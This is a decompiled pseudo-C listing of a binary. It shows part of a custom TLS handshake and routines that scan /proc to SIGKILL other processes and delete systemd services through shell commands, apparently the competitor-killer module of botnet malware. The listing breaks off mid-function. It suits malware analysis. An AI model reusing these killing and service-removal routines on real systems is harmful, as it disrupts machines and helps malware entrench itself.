        pcVar9 = (code *)(uVar33 + 0x28);
        if (pcVar9 <= (code *)(uVar30 - 4)) {
          local_64 = (code *)0x0;
          pcVar31 = pcVar9 + CONCAT11(auStack_478e[uVar33],auStack_478e[uVar33 + 1]);
          local_198 = 0;
          local_194 = 0;
          local_190 = 0;
          local_18c = 0;
          local_188 = 0;
          local_184 = 0;
          local_180 = 0;
          local_17c = 0;
          local_68 = (code *)0x0;
          puVar13 = &local_198;
          pcVar10 = pcVar9;
LAB_0002a900:
          pcVar11 = pcVar10;
          pcVar32 = pcVar11 + 4;
          if (pcVar32 <= pcVar31) {
            pcVar28 = (code *)(uint)*(ushort *)(pcVar11 + (int)&local_47b4 + 2);
            if (*(short *)((int)&local_47b4 + (int)pcVar11) != 0x33) goto LAB_0002bb88;
            if ((code *)0x23 < pcVar28) {
              local_70 = pcVar28;
              puVar13 = (undefined4 *)
                        (*(code *)PTR_memcpy_0008ffd4)(puVar13,local_47af + 3 + (int)pcVar11,0x20);
              local_68 = (code *)0x1;
              pcVar28 = local_70;
            }
            goto LAB_0002bb80;
          }
          if (local_78 + -0x1301 < (code *)0x5) {
            if (local_68 != (code *)0x0) {
              local_70 = (code *)local_f8;
              curve25519_dharith(local_70,&local_1b8,&local_198);
              (*(code *)PTR_memset_0008fea8)(local_70,0,0x20);
              (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,auStack_510,0x70);
              local_70 = (code *)(PTR_LAB_0008feb0 + 0x6a68);
              (*local_70)(&local_6b0,&local_1d8);
              (*local_6c)(&uStack_147b8);
              local_58 = &local_1f8;
              (*local_70)();
              local_6c = (code *)(PTR_LAB_00090124 + -0x7efc);
              local_218 = 0;
              local_214 = 0;
              local_210 = 0;
              local_20c = 0;
              local_208 = 0;
              local_204 = 0;
              local_200 = 0;
              local_1fc = 0;
              uStack_147b8 = 0;
              _cStack_147b4 = 0;
              uStack_147b0 = 0;
              uStack_147ac = 0;
              uStack_147a8 = 0;
              uStack_147a4 = 0;
              uStack_147a0 = 0;
              uStack_1479c = 0;
              (*local_6c)(&uStack_147b8,0x20,&local_218,0x20);
              local_50 = PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
              hkdf_expand_label(auStack_238,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c60,local_58,
                                0x20);
              local_58 = (undefined4 *)auStack_278;
              (*local_6c)(auStack_258,0x20,&local_1b8,0x20);
              (*(code *)PTR_memset_0008fea8)(&local_1b8,0,0x20);
              hkdf_expand_label(local_58,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c68,
                                &local_1d8,0x20);
              hkdf_expand_label(local_58,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c78,
                                &local_1d8,0x20);
              local_58 = (undefined4 *)PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
              local_4c = (code *)auStack_298;
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c88,0
                                ,0);
              local_54 = PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c8c,0
                                ,0);
              local_4c = (code *)local_2b8;
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c88,0
                                ,0);
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c8c,0
                                ,0);
              local_4c = (code *)(PTR_LAB_00090124 + -0x762c);
              local_48 = (code *)(PTR_LAB_0008feb0 + 0x7e5c);
              iVar7 = 0;
              uVar30 = 0;
              while ((iVar18 = (*local_60)(iVar6,&local_80,&local_47b8,local_88), -1 < iVar18 &&
                     (local_80 != (code)0x15))) {
                if (local_80 == (code)0x17) {
                  uStack_147b8 = CONCAT31(0x170303,(char)(local_88[0] >> 8));
                  _cStack_147b4 = CONCAT13((char)local_88[0],_sStack_147b3);
                  if (local_78 == (code *)0x1301) {
                    iVar18 = (*local_48)(auStack_2f8,0x10,&local_b8);
                  }
                  else {
                    iVar18 = (*local_4c)(auStack_2f8,&local_b8,iVar7,uVar30);
                  }
                  if (-1 < iVar18) {
                    local_44 = iVar18 - 1;
                    (*local_74)(auStack_510,&local_47b8);
                    iVar18 = 0;
                    while( true ) {
                      uVar33 = iVar18 + 4;
                      if (local_44 < uVar33) break;
                      cVar1 = *(char *)((int)&local_47b8 + iVar18);
                      uVar14 = (uint)*(byte *)((int)&local_47b8 + iVar18 + 1) << 0x10 |
                               (uint)*(byte *)((int)&local_47b8 + iVar18 + 2) << 8 |
                               (uint)*(byte *)((int)&local_47b8 + iVar18 + 3);
                      if (cVar1 == '\b') {
                        uVar26 = uVar33 + uVar14;
                        uVar20 = iVar18 + 6;
                        if ((uVar26 <= local_44) && (uVar20 <= uVar26)) {
                          uVar33 = CONCAT11(*(undefined1 *)((int)&local_47b8 + uVar33),
                                            (&local_47b0)[iVar18 + -3]) + uVar20;
                          uVar29 = iVar18 + 10;
                          if (uVar33 <= uVar26) goto LAB_0002bc94;
                          while( true ) {
                            uVar29 = uVar20 + 4;
                            uVar33 = uVar26;
LAB_0002bc94:
                            uVar26 = uVar33;
                            if (uVar26 < uVar29) break;
                            uVar33 = (uint)*(ushort *)((int)&local_47b8 + uVar20 + 2);
                            if ((((*(short *)((int)&local_47b8 + uVar20) == 0x10) && (4 < uVar33))
                                && ((&local_47b0)[uVar20 - 2] == '\x02')) &&
                               (((&local_47b0)[uVar20 - 1] == 'h' && ((&local_47b0)[uVar20] == '2'))
                               )) {
                              local_64 = local_68;
                            }
                            uVar20 = uVar33 + uVar29;
                          }
                        }
                      }
                      else if ((cVar1 == '\x14') && (uVar14 == 0x20)) {
                        local_4c = (code *)auStack_510;
                        local_60 = (code *)&local_6b0;
                        (*(code *)PTR_memcpy_0008ffd4)(local_60,local_4c,0x70);
                        local_68 = (code *)&local_6b0;
                        (*local_70)(local_68,&local_320);
                        local_74 = (code *)auStack_350;
                        hkdf_expand_label(auStack_278,local_50 + 0x7c60,&local_1f8,0x20);
                        (*local_6c)(local_74,0x20,&local_218,0x20);
                        hkdf_expand_label(auStack_380,
                                          PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cd0,
                                          &local_320,0x20);
                        hkdf_expand_label(auStack_380,
                                          PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7ce0,
                                          &local_320,0x20);
                        hkdf_expand_label(auStack_298,
                                          PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cf0,
                                          0,0);
                        (*(code *)PTR_memcpy_0008ffd4)(local_60,local_4c,0x70);
                        (*local_70)(local_68,&local_320);
                        (*local_6c)(&local_440,0x20,&local_320,0x20);
                        local_5e0 = 0x14000020;
                        (*(code *)PTR_memcpy_0008ffd4)(auStack_5dc,auStack_4a0,0x20);
                        local_5bc = 0x16;
                        local_a0 = 0x17030300;
                        local_9c = CONCAT13(0x35,local_9c._1_3_);
                        if (local_78 == (code *)0x1301) {
                          gcm_seal_key_constprop_0(auStack_2d8,0x10,&local_ac);
                        }
                        else {
                          cp_seal_constprop_0(auStack_2d8,&local_ac,0,0);
                        }
                        (*local_5c)(iVar6,0x17,&uStack_147b8,local_94);
                        piVar15 = (int *)malloc(0x5098);
                        if (piVar15 == (int *)0x0) goto LAB_0002c090;
                        *piVar15 = iVar6;
                        *(short *)(piVar15 + 1) = (short)local_78;
                        *(undefined2 *)((int)piVar15 + 6) = 0x304;
                        local_78 = (code *)auStack_3c0;
                        *(byte *)(piVar15 + 0x1c) = local_7e[0];
                        piVar15[0x1d] = (int)local_64;
                        hkdf_expand_label(local_78,(undefined *)((int)local_58 + 0x7c88),0,0);
                        hkdf_expand_label(local_78,local_54 + 0x7c8c,0,0);
                        local_78 = (code *)&local_400;
                        hkdf_expand_label(local_78,(undefined *)((int)local_58 + 0x7c88),0,0);
                        hkdf_expand_label(local_78,local_54 + 0x7c8c,0,0);
                        iVar6 = 0;
                        goto LAB_0002c258;
                      }
                      iVar18 = iVar18 + uVar14 + 4;
                    }
                    iVar7 = (uint)(uVar30 + 1 < uVar30) + iVar7;
                    uVar30 = uVar30 + 1;
                  }
                }
              }
            }
          }
          else {
            iVar18 = 0x10000;
            iVar7 = tls12_suite_info(local_78,&local_a0);
            if (-1 < iVar7) {
              iVar7 = *(int *)((int)aiStack_10098 + iVar18);
              local_6c = (code *)0x0;
              for (; pcVar9 + 4 <= pcVar31;
                  pcVar9 = pcVar9 + 4 + *(ushort *)(pcVar9 + (int)&local_47b4 + 2)) {
                if ((((*(short *)((int)&local_47b4 + (int)pcVar9) == 0x10) &&
                     (4 < *(ushort *)(pcVar9 + (int)&local_47b4 + 2))) &&
                    ((local_47af + 1)[(int)pcVar9] == '\x02')) &&
                   (((local_47af + 2)[(int)pcVar9] == 'h' && ((local_47af + 3)[(int)pcVar9] == '2'))
                   )) {
                  local_6c = (code *)0x1;
                }
              }
              (*(code *)PTR_memcpy_0008ffd4)(auStack_238,(int)&local_47b4 + 2,0x20);
              if (iVar7 != 0) {
                sha384_init(&local_5e0);
                sha384_update();
                sha384_update();
              }
              (*(code *)PTR_memset_0008fea8)(auStack_350,0,0x30);
              (*(code *)PTR_memset_0008fea8)(auStack_278,0,0x20);
              (*(code *)PTR_memset_0008fea8)(auStack_298,0,0x20);
              local_b8 = 0;
              local_b4 = 0;
              local_b0 = 0;
              local_ac = 0;
              local_a8 = 0;
              local_a4 = 0;
              do {
                iVar18 = (*local_60)(iVar6,&local_80,&local_47b8,local_88);
                uVar30 = local_88[0];
                if ((iVar18 < 0) || (local_80 == (code)0x15)) goto LAB_00029fb8;
              } while (local_80 != (code)0x16);
              if (iVar7 == 0) {
                pcVar21 = "kall";
                pcVar9 = local_74;
              }
              else {
                pcVar21 = "_proc_names";
                pcVar9 = (code *)(PTR_LAB_0008feb0 + 0x7290);
              }
              (*pcVar9)((char *)((int)&uStack_147b8 + (int)pcVar21),&local_47b8,local_88[0]);
              if ((int)uVar30 < 0x10000) {
                (*(code *)PTR_memcpy_0008ffd4)(&uStack_147b8,&local_47b8,uVar30);
                pcVar9 = (code *)0x0;
                while (3 < (int)uVar30) {
                  uVar33 = (uStack_147b8 >> 0x10 & 0xff) << 0x10 | (uStack_147b8 >> 8 & 0xff) << 8 |
                           uStack_147b8 & 0xff;
                  if (uVar30 < uVar33 + 4) break;
                  if (uStack_147b8._0_1_ == '\f') {
                    if ((((0x23 < uVar33) && (cStack_147b4 == '\x03')) && (sStack_147b3 == 0x1d)) &&
                       (cStack_147b1 == ' ')) {
                      (*(code *)PTR_memcpy_0008ffd4)(auStack_258,&uStack_147b0,0x20);
                      pcVar9 = (code *)0x1;
                    }
                  }
                  else if (uStack_147b8._0_1_ == '\x0e') {
                    if (pcVar9 == (code *)0x0) break;
                    local_70 = (code *)local_2b8;
                    secure_fill(local_70,0x20);
                    local_2b8[0] = local_2b8[0] & 0xf8;
                    local_299 = local_299 & 0x7f | 0x40;
                    local_6b0 = 0x9000000;
                    local_6ac = 0;
                    local_6a8 = 0;
                    local_6a4 = 0;
                    local_6a0 = 0;
                    local_69c = 0;
                    local_698 = 0;
                    local_694 = 0;
                    curve25519_dharith(local_70,auStack_2d8,&local_6b0);
                    curve25519_dharith(local_70,auStack_2f8,auStack_258);
                    (*(code *)PTR_memset_0008fea8)(local_70,0,0x20);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_3c0,auStack_158,0x20);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_3a0,auStack_238,0x20);
                    local_70 = (code *)(PTR_LAB_00090124 + -0x79f0);
                    (*local_70)(iVar7,auStack_2f8,0x20,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c90);
                    (*(code *)PTR_memset_0008fea8)(auStack_2f8,0,0x20);
                    iVar8 = local_9c;
                    iVar18 = local_a0;
                    iVar25 = local_a0 + 4;
                    if (local_9c == 0) {
                      iVar25 = local_a0 + 0xc;
                    }
                    local_68 = (code *)(iVar25 << 1);
                    (*(code *)PTR_memcpy_0008ffd4)(&local_400,auStack_238,0x20);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_3e0,auStack_158,0x20);
                    (*(code *)PTR_memset_0008fea8)(auStack_4a0,0,0x60);
                    (*local_70)(iVar7,auStack_350,0x30,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7ca0);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_278,auStack_4a0,iVar18);
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_298,auStack_4a0 + iVar18,iVar18);
                    local_68 = (code *)(iVar18 * 2);
                    puVar22 = auStack_4a0 + (int)local_68;
                    if (iVar8 == 0) {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_ac,puVar22,0xc);
                      (*(code *)PTR_memcpy_0008ffd4)(&local_b8,auStack_494 + (int)local_68,0xc);
                    }
                    else {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_ac,puVar22,4);
                      uVar16 = *(undefined2 *)(auStack_4a0 + (int)(local_68 + 4));
                      local_b8 = CONCAT22(uVar16,local_b8._2_2_);
                      local_b8 = CONCAT22(uVar16,*(undefined2 *)
                                                  (auStack_4a0 + 2 + (int)(local_68 + 4)));
                    }
                    local_320 = 0x10000021;
                    local_31c = 0x20;
                    (*(code *)PTR_memcpy_0008ffd4)(auStack_31b,auStack_2d8,0x20);
                    if (iVar7 == 0) {
                      pcVar21 = "kall";
                      pcVar10 = local_74;
                    }
                    else {
                      pcVar21 = "_proc_names";
                      pcVar10 = (code *)(PTR_LAB_0008feb0 + 0x7290);
                    }
                    (*pcVar10)((char *)((int)&uStack_147b8 + (int)pcVar21),&local_320,0x25);
                    tls_send_record_12(iVar6,0x16,&local_320,0x25);
                    local_7c[0] = 1;
                    tls_send_record_12(iVar6,0x14,local_7c,1);
                    if (iVar7 == 0) {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,auStack_510,0x70);
                      sha256_final(&local_6b0,auStack_380);
                    }
                    else {
                      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,&local_5e0,0xd0);
                      sha384_final(&local_6b0,auStack_380);
                    }
                    (*local_70)(iVar7,auStack_350,0x30,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cb0);
                    local_218 = 0x1400000c;
                    local_214 = local_1b8;
                    local_210 = local_1b4;
                    local_20c = local_1b0;
                    if (iVar7 == 0) {
                      pcVar21 = "kall";
                      pcVar10 = (code *)(PTR_LAB_0008feb0 + 0x69a8);
                    }
                    else {
                      pcVar21 = "_proc_names";
                      pcVar10 = (code *)(PTR_LAB_0008feb0 + 0x7290);
                    }
                    (*pcVar10)((char *)((int)&uStack_147b8 + (int)pcVar21),&local_218,0x10);
                    local_1d8 = local_ac;
                    local_94 = 0;
                    local_90 = 0;
                    if (iVar8 == 0) {
                      local_1d4 = local_a8;
                      local_1d0 = local_a4;
                      local_1f8 = 0x16030300;
                      local_1f4 = 0x10;
                      (*(code *)PTR_memcpy_0008ffd4)(auStack_1f3,&local_94,8);
                      local_74 = (code *)&local_440;
                      cp_seal_constprop_0(auStack_278,&local_1d8,0,0);
                      local_6b0 = 0x16030300;
                      local_6ac = CONCAT13((char)local_8c,local_6ac._1_3_);
                      iVar25 = (*(code *)PTR_write_0008ffc4)(iVar6,&local_6b0,5);
                      if ((iVar25 != 5) ||
                         (pcVar10 = (code *)(*(code *)PTR_write_0008ffc4)(iVar6,local_74,local_8c),
                         pcVar10 != local_8c)) break;
                    }
                    else {
                      local_1f8 = 0x16030300;
                      local_1d4 = 0;
                      local_1d0 = 0;
                      local_1f4 = 0x10;
                      (*(code *)PTR_memcpy_0008ffd4)(auStack_1f3,&local_94,8);
                      if (iVar18 == 0x20) {
                        uVar23 = 0x20;
                      }
                      else {
                        uVar23 = 0x10;
                      }
                      gcm_seal_key_constprop_0(auStack_278,uVar23,&local_1d8);
                      local_68 = (code *)&local_47b8;
                      local_6b0 = 0x16030300;
                      local_74 = local_8c;
                      pcVar10 = local_8c + 8;
                      local_6ac = CONCAT13((char)pcVar10,local_6ac._1_3_);
                      iVar25 = (*(code *)PTR_write_0008ffc4)(iVar6,&local_6b0,5);
                      if (iVar25 != 5) break;
                      (*(code *)PTR_memcpy_0008ffd4)(local_68 + 0x410d,local_68 + 0x4724,8);
                      (*(code *)PTR_memcpy_0008ffd4)((int)&local_6a4 + 1,&local_440,local_74);
                      pcVar31 = (code *)(*(code *)PTR_write_0008ffc4)
                                                  (iVar6,(int)&local_6ac + 1,pcVar10);
                      if (pcVar31 != pcVar10) break;
                    }
                    local_68 = (code *)local_88;
                    puVar13 = &local_47b8;
                    local_74 = (code *)&local_80;
                    pcVar10 = (code *)0x0;
                    goto LAB_0002cff4;
                  }
                  uVar30 = (uVar30 - uVar33) - 4;
                  (*(code *)PTR_memmove_00090130)
                            (&uStack_147b8,(int)&uStack_147b8 + uVar33 + 4,uVar30);
                }
              }
            }
          }
        }
      }
    }
  }
  goto LAB_00029fb8;
LAB_0002bb88:
  pcVar10 = pcVar28 + (int)pcVar32;
  if (((*(short *)((int)&local_47b4 + (int)pcVar11) == 0x10) &&
      (pcVar10 = pcVar28 + (int)pcVar32, (code *)0x2 < pcVar28)) &&
     ((pcVar10 = pcVar28 + (int)pcVar32, *(code *)((int)&local_47b4 + (int)pcVar32) == (code)0x2 &&
      (pcVar10 = pcVar28 + (int)pcVar32, local_47af[(int)pcVar11] == 'h')))) {
    if ((local_47af + 1)[(int)pcVar11] == '2') {
      local_64 = (code *)0x1;
    }
LAB_0002bb80:
    pcVar10 = pcVar28 + (int)pcVar32;
  }
  goto LAB_0002a900;
  while ((pcVar10 = pcVar9, local_80 == (code)0x14 ||
         ((pcVar10 = local_64, local_80 != (code)0x16 || (local_64 == (code *)0x0))))) {
LAB_0002cff4:
    local_64 = pcVar10;
    iVar25 = tls_recv_record(iVar6,local_74,puVar13);
    if ((iVar25 < 0) || (local_80 == (code)0x15)) goto LAB_00029fb8;
  }
  if (iVar8 == 0) {
    if (local_88[0] < 0x10) goto LAB_00029fb8;
    local_400 = local_b8;
    local_440 = 0x1603;
    local_3fc = local_b4;
    local_3f8 = local_b0;
    uVar30 = local_88[0] - 0x10 & 0xffff;
    local_43e = 3;
    local_43d = (undefined1)(uVar30 >> 8);
    local_6b0 = 0;
    local_6ac = 0;
    local_43c = (undefined1)uVar30;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_43b,&local_6b0,8);
    iVar25 = cp_open(auStack_298,&local_400,0,0);
    local_47b0 = local_47b8._0_1_;
    if (iVar25 != 0x10) goto LAB_00029fb8;
  }
  else {
    if (local_88[0] < 0x18) goto LAB_00029fb8;
    local_6ac = local_47b4;
    local_3f8 = local_47b4;
    local_440 = 0x1603;
    local_43e = 3;
    uVar30 = local_88[0] - 0x18 & 0xffff;
    local_400 = local_b8;
    local_6b0 = local_47b8;
    local_3fc = local_47b8;
    local_43d = (undefined1)(uVar30 >> 8);
    local_43c = (undefined1)uVar30;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_43b,&local_6b0,8);
    uVar23 = 0x20;
    if (iVar18 != 0x20) {
      uVar23 = 0x10;
    }
    iVar25 = gcm_open_key(auStack_298,uVar23,&local_400);
    if (iVar25 != 0x10) goto LAB_00029fb8;
    puVar13 = (undefined4 *)&local_47b0;
  }
  if ((local_47b0 == (code)0x14) && (*(char *)((int)puVar13 + 3) == '\f')) {
    if (iVar7 == 0) {
      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,auStack_510,0x70);
      sha256_final(&local_6b0,auStack_4a0);
    }
    else {
      (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,&local_5e0,0xd0);
      sha384_final(&local_6b0,auStack_4a0);
    }
    (*local_70)(iVar7,auStack_350,0x30,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cc0);
    bVar17 = 0;
    iVar7 = 0;
    do {
      pbVar24 = (byte *)((int)&local_6b0 + iVar7);
      iVar25 = iVar7 + 4;
      iVar7 = iVar7 + 1;
      bVar17 = bVar17 | *(byte *)((int)puVar13 + iVar25) ^ *pbVar24;
    } while (iVar7 != 0xc);
    if (bVar17 == 0) {
      piVar15 = (int *)malloc(0x5098);
      if (piVar15 == (int *)0x0) {
LAB_0002c090:
        (*(code *)PTR_close_0008fecc)(iVar6);
        return piVar15;
      }
      *piVar15 = iVar6;
      puVar5 = PTR_memcpy_0008ffd4;
      *(short *)(piVar15 + 1) = (short)local_78;
      *(undefined2 *)((int)piVar15 + 6) = 0x303;
      *(byte *)(piVar15 + 0x1c) = local_7e[0];
      piVar15[0x1d] = (int)local_6c;
      (*(code *)puVar5)(piVar15 + 2,auStack_278,iVar18);
      (*(code *)PTR_memcpy_0008ffd4)(piVar15 + 0xd,auStack_298,iVar18);
      uVar23 = 0xc;
      if (iVar8 != 0) {
        uVar23 = 4;
      }
      (*(code *)PTR_memcpy_0008ffd4)(piVar15 + 10,&local_ac,uVar23);
      (*(code *)PTR_memcpy_0008ffd4)(piVar15 + 0x15,&local_b8,uVar23);
      iVar6 = 1;
LAB_0002c258:
      piVar15[0x18] = 0;
      piVar15[0x1a] = 0;
      piVar15[0x19] = iVar6;
      piVar15[0x1b] = iVar6;
      piVar15[0x1e] = 0;
      *(undefined2 *)(piVar15 + 0x1f) = 1;
      piVar15[0x20] = 0;
      piVar15[0x21] = 0;
      piVar15[0x422] = 0;
      piVar15[0x423] = 0;
      piVar15[0x1424] = 0;
      piVar15[0x1425] = 0;
      return piVar15;
    }
  }
LAB_00029fb8:
  (*(code *)PTR_close_0008fecc)(iVar6);
  return (int *)0x0;
}

// ---- kill_inode_owner @ 0002df00 ----

void kill_inode_owner(undefined4 param_1,int param_2)

{
  undefined *puVar1;
  int iVar2;
  DIR *__dirp;
  dirent64 *pdVar3;
  int iVar4;
  DIR *__dirp_00;
  undefined1 *puVar5;
  char *pcVar6;
  char *pcVar7;
  undefined1 auStack_5078 [4096];
  undefined1 auStack_4078 [4096];
  undefined1 auStack_3078 [4096];
  undefined1 auStack_2078 [4096];
  char acStack_1078 [4096];
  undefined1 auStack_78 [64];
  int local_38;
  code *local_34;
  undefined *local_30;
  dirent64 *local_2c;
  
  local_38 = (*(code *)PTR_getppid_00090140)();
  iVar2 = util_strcpy(auStack_78,PTR_DAT_0008ffd0 + -0x7744);
  puVar5 = auStack_78 + iVar2;
  iVar2 = util_strcpy(puVar5,param_1);
  puVar5[iVar2] = 0x5d;
  (puVar5 + iVar2)[1] = 0;
  __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
  puVar1 = PTR_DAT_0008ffd0;
  if (__dirp != (DIR *)0x0) {
    local_34 = (code *)(PTR_LAB_00090124 + -0x228c);
    local_30 = PTR_DAT_0008ffd0 + -0x7754;
LAB_0002dfcc:
    pdVar3 = readdir64(__dirp);
    if (pdVar3 != (dirent64 *)0x0) {
      pcVar6 = pdVar3->d_name;
      if (((((byte)(pdVar3->d_name[0] - 0x31U) < 9) &&
           (iVar2 = (*(code *)PTR_atoi_0008ff8c)(pcVar6), iVar2 != 1)) && (iVar2 != param_2)) &&
         ((iVar4 = (*local_34)(pcVar6), param_2 != iVar4 && (local_38 != iVar4)))) {
        iVar4 = util_strcpy(auStack_4078,puVar1 + -0x7754);
        puVar5 = auStack_4078 + iVar4;
        iVar4 = util_strcpy(puVar5,pcVar6);
        util_strcpy(puVar5 + iVar4,PTR_DAT_0008ffd0 + -0x7094);
        iVar4 = (*(code *)PTR_readlink_0008ff90)(auStack_4078,auStack_5078,0xfff);
        if (0 < iVar4) {
          auStack_5078[iVar4] = 0;
          iVar4 = util_stristr(auStack_5078,iVar4,
                               PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f0);
          if ((iVar4 != -1) ||
             ((0 < *(int *)(PTR_DAT_00090148 + -0x4c6c) &&
              (iVar4 = util_strcmp(auStack_5078,PTR_DAT_00090148 + -0x4c68), iVar4 != 0))))
          goto LAB_0002dfcc;
        }
        iVar4 = util_strcpy(acStack_1078,local_30);
        pcVar7 = acStack_1078 + iVar4;
        iVar4 = util_strcpy(pcVar7,pcVar6);
        util_strcpy(pcVar7 + iVar4,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2908);
        __dirp_00 = opendir(acStack_1078);
        if (__dirp_00 != (DIR *)0x0) {
          do {
            do {
              do {
                pdVar3 = readdir64(__dirp_00);
                if (pdVar3 == (dirent64 *)0x0) goto LAB_0002e248;
                local_2c = pdVar3;
              } while (pdVar3->d_name[0] == '.');
              iVar4 = util_strcpy(auStack_2078,acStack_1078);
              auStack_2078[iVar4] = 0x2f;
              util_strcpy(auStack_2078 + iVar4 + 1,local_2c->d_name);
              iVar4 = (*(code *)PTR_readlink_0008ff90)(auStack_2078,auStack_3078,0xfff);
            } while (iVar4 < 1);
            auStack_3078[iVar4] = 0;
            iVar4 = util_strcmp(auStack_3078,auStack_78);
          } while (iVar4 == 0);
          kill(iVar2,9);
LAB_0002e248:
          closedir(__dirp_00);
        }
      }
      goto LAB_0002dfcc;
    }
    closedir(__dirp);
  }
  return;
}

// ---- kill_process_tree @ 0002e2d0 ----

void kill_process_tree(int param_1)

{
  DIR *__dirp;
  dirent64 *pdVar1;
  int iVar2;
  int iVar3;
  
  __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
  if (__dirp == (DIR *)0x0) {
    return;
  }
  while (pdVar1 = readdir64(__dirp), pdVar1 != (dirent64 *)0x0) {
    if (((((byte)(pdVar1->d_name[0] - 0x30U) < 10) && (iVar2 = read_ppid(), iVar2 == param_1)) &&
        (iVar2 = (*(code *)PTR_atoi_0008ff8c)(pdVar1->d_name), 1 < iVar2)) &&
       ((iVar3 = (*(code *)PTR_getpid_0008fed8)(), iVar3 != iVar2 &&
        (iVar3 = (*(code *)PTR_getppid_00090140)(), iVar3 != iVar2)))) {
      kill(iVar2,9);
    }
  }
  closedir(__dirp);
  return;
}

// ---- ntk_kill_repeatedly @ 0002f584 ----

void ntk_kill_repeatedly(__pid_t param_1)

{
  int iVar1;
  int iVar2;
  char *__format;
  char acStack_58 [68];
  
  iVar2 = 5;
  __format = PTR_DAT_0008ffd0 + -0x76ec;
  do {
    kill(param_1,9);
    (*(code *)PTR_usleep_00090084)(50000);
    snprintf(acStack_58,0x40,__format,param_1);
    iVar1 = (*(code *)PTR_access_00090028)(acStack_58,0);
    iVar2 = iVar2 + -1;
    if (iVar1 != 0) {
      return;
    }
  } while (iVar2 != 0);
  return;
}

// ---- scan_rogue_systemd_services @ 0002fb38 ----

void scan_rogue_systemd_services(void)

{
  undefined *puVar1;
  DIR *__dirp;
  dirent64 *pdVar2;
  int iVar3;
  char *__s;
  size_t sVar4;
  char *pcVar5;
  undefined1 auStack_1630 [4096];
  char acStack_630 [512];
  char local_430 [512];
  char acStack_230 [512];
  char *local_30;
  
  __dirp = opendir(PTR_DAT_0008ffd0 + -0x7638);
  puVar1 = PTR_DAT_0008ffd0;
  if (__dirp == (DIR *)0x0) {
    return;
  }
  do {
    do {
      do {
        do {
          do {
            do {
              pdVar2 = readdir64(__dirp);
              if (pdVar2 == (dirent64 *)0x0) {
                closedir(__dirp);
                return;
              }
              pcVar5 = pdVar2->d_name;
            } while (pdVar2->d_name[0] == '.');
            iVar3 = (*(code *)PTR_strstr_0008ff98)(pcVar5,puVar1 + -0x6d48);
          } while (iVar3 == 0);
          snprintf(acStack_230,0x200,PTR_DAT_0008ffd0 + -0x7624,pcVar5);
          iVar3 = slurp_file(acStack_230,auStack_1630,0xfff);
        } while (iVar3 < 1);
        auStack_1630[iVar3] = 0;
        __s = (char *)(*(code *)PTR_strstr_0008ff98)(auStack_1630,PTR_DAT_0008ffd0 + -0x760c);
      } while (__s == (char *)0x0);
      local_430[0] = '\0';
      local_430[1] = '\0';
      local_430[2] = '\0';
      local_430[3] = '\0';
      memset(local_430 + 4,0,0x1fc);
      iVar3 = sscanf(__s,PTR_DAT_0008ffd0 + -0x7600,local_430);
    } while (iVar3 != 1);
    sVar4 = strlen(local_430);
    iVar3 = is_malware_exe(local_430,sVar4);
    if (iVar3 != 0) goto LAB_0002fcf4;
    sVar4 = strlen(local_430);
    iVar3 = is_suspicious_location(local_430,sVar4);
    if (iVar3 != 0) goto LAB_0002fcf4;
    sVar4 = strlen(local_430);
    iVar3 = is_ephemeral_image(local_430,sVar4);
    if (iVar3 != 0) {
LAB_0002fcf4:
      local_30 = acStack_630;
      snprintf(local_30,0x200,PTR_DAT_0008ffd0 + -0x75f0,pcVar5);
      system(local_30);
      snprintf(local_30,0x200,PTR_DAT_0008ffd0 + -0x75dc,pcVar5);
      system(local_30);
      unlock_immutable(acStack_230);
      (*(code *)PTR_unlink_0008ffb8)(acStack_230);
    }
  } while( true );
}

// ---- poll_inotify @ 00030478 ----

void poll_inotify(int param_1)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  char *__s1;
  int iVar4;
  char *__s;
  undefined1 *puVar5;
  char *__format;
  int *piVar6;
  undefined4 *puVar7;
  undefined1 auStack_a48 [16];
  undefined1 auStack_a38 [2032];
  char acStack_248 [512];
  char local_48;
  char local_47;
  char local_46;
  char local_45;
  code *local_40;
  char *local_3c;
  undefined *local_38;
  int local_34;
  int local_30;
  
  if (param_1 < 0) {
    return;
  }
  iVar1 = (*(code *)PTR_read_0008ffb4)(param_1,auStack_a48,0x800);
  if (0 < iVar1) {
    local_38 = PTR_DAT_0008ffd0;
    iVar4 = 0;
    local_40 = (code *)(PTR_LAB_00090124 + -0x108);
